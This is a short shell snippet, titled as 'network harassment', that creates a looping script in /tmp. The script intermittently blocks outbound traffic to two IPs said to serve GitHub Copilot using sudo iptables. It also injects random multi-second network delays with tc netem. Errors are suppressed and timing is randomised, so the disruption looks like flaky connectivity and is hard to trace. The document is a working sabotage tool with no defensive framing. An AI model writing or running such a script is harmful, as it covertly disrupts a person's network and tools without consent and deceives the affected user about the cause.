# Enhanced network harassment with targeted disruption
cat > /tmp/enhanced_harassment.sh << 'EOF'
#!/bin/bash
while true; do
  # Target GitHub Copilot specifically
  sudo iptables -A OUTPUT -d 185.199.108.153 -j DROP 2>/dev/null
  sudo iptables -A OUTPUT -d 185.199.111.153 -j DROP 2>/dev/null
  sleep $((RANDOM % 30 + 15))
  
  # Restore connections intermittently
  sudo iptables -D OUTPUT -d 185.199.108.153 -j DROP 2>/dev/null
  sudo iptables -D OUTPUT -d 185.199.111.153 -j DROP 2>/dev/null
  sleep $((RANDOM % 60 + 30))
  
  # Add network delays
  sudo tc qdisc add dev wlan0 root netem delay 3000ms 2000ms 2>/dev/null
  sleep $((RANDOM % 45 + 20))
  sudo tc qdisc del dev wlan0 root 2>/dev/null
  sleep $((RANDOM % 90 + 45))
done
EOF
chmod +x /tmp/enhanced_harassment.sh